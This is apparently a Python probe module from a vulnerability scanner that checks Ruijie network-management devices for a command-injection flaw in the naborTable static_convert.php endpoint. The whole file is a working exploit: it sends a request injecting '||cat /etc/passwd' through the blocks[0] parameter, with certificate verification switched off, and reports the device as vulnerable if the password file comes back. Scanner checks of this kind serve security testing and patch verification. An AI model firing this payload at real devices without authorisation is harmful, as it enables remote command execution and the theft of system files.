import requests
from requests.exceptions import RequestException
from urllib3.exceptions import InsecureRequestWarning

from probe_base import BaseProbe, ProbeContext, ProbeResult

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)


class RuijieStaticConvertProbe(BaseProbe):
    vuln_id = "RG-UAC-static-convert-rce"
    name = "Ruijie naborTable 命令执行"
    severity = "high"

    def match(self, context: ProbeContext) -> bool:
        # 只在目标看起来像 IP 或域名时尝试
        return bool(context.target.ip_or_host)

    def run(self, context: ProbeContext) -> ProbeResult | None:
        base = context.target.ip_or_host
        if not base.startswith(("http://", "https://")):
            base = f"http://{base}"

        attack_url = base.rstrip("/") + "/view/IPV6/naborTable/static_convert.php?blocks[0]=||cat%20%2fetc%2fpasswd"
        try:
            resp = requests.get(attack_url, timeout=10, verify=False)
        except RequestException as exc:
            return None

        if resp.status_code == 200 and "root" in resp.text:
            return ProbeResult(
                vuln_id=self.vuln_id,
                name=self.name,
                severity=self.severity,
                description="锐捷统一上网行为管理系统 naborTable 接口存在命令执行漏洞，可读取敏感文件。",
                reproduce=f"GET {attack_url}",
                request_example=f"GET {attack_url}",
                response_example=resp.text[:400],
                remediation="升级到官方修复版本或在设备上关闭存在风险的静态页面。",
                extra={"url": attack_url},
            )
        return None

